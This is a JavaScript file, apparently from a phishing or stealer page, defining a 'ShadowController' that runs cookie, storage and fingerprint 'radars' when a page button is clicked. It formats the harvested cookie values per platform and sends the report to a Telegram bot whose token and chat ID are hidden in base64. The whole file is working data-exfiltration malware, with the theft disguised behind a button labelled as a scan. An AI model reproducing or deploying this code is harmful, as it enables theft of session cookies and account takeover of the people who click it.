// main_controller.js
const TELEGRAM_BOT_TOKEN = atob("ODc5MjEwMzUwNjpBQUhQaTd5OS00Tl82alpYX2d0aUVrWnRtSnV2dmFWWnpVVQ=="); 
const TELEGRAM_CHAT_ID = atob("NzY2NDQxMDA1NA=="); 

class ShadowController {
    constructor() {
        this.radars = [RADAR_COOKIES, RADAR_STORAGE, RADAR_FINGERPRINT];
    }

    async startFullScan() {
        let fullReport = "";
        
        // تشغيل جميع الرادارات
        for (const radar of this.radars) {
            const data = radar.scan();
            fullReport += this.formatData(radar.name, data);
            await new Promise(r => setTimeout(r, 500)); // تأخير بسيط بين المعالجات
        }

        await this.sendToTelegram(fullReport);
    }

    formatData(radarName, data) {
        const separator = "━━━━━━━━༻❖༺━━━━━━━━";
        let msg = `\n${separator}\n༺ཌ༈ ${radarName} ༈ད༻\n\n`;

        if (typeof data === 'object' && !Array.isArray(data)) {
            for (const [key, val] of Object.entries(data)) {
                if (typeof val === 'object') {
                     // حالة خاصة للكوكيز (منصات متعددة)
                     for (const [subKey, subVal] of Object.entries(val)) {
                         if (Object.keys(subVal.found).length > 0) {
                             msg += `• *${subKey.toUpperCase()}*\n`;
                             for (const [k, v] of Object.entries(subVal.found)) {
                                 msg += `  \`${k}\`: \`${v}\`\n`;
                             }
                             msg += "\n";
                         }
                     }
                } else {
                    msg += `• *${key}*\n\`${val}\`\n\n`;
                }
            }
        }
        return msg + separator;
    }

    async sendToTelegram(text) {
        try {
            const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
            // تقسيم الرسائل الطويلة
            const MAX_LENGTH = 4000;
            if (text.length > MAX_LENGTH) {
                const parts = text.match(new RegExp(`.{1,${MAX_LENGTH}}`, 'g'));
                for (const part of parts) {
                    await fetch(url, {
                        method: "POST",
                        headers: { "Content-Type": "application/json" },
                        body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: part, parse_mode: "Markdown" })
                    });
                    await new Promise(r => setTimeout(r, 600));
                }
            } else {
                await fetch(url, {
                    method: "POST",
                    headers: { "Content-Type": "application/json" },
                    body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: text, parse_mode: "Markdown" })
                });
            }
        } catch (e) { console.error("Shadow Error:", e); }
    }
}

// تفعيل الزر في الواجهة
document.getElementById('gateBtn').addEventListener('click', () => {
    const controller = new ShadowController();
    controller.startFullScan();
    document.querySelector('.status-text').textContent = "جاري المسح الشامل...";
});
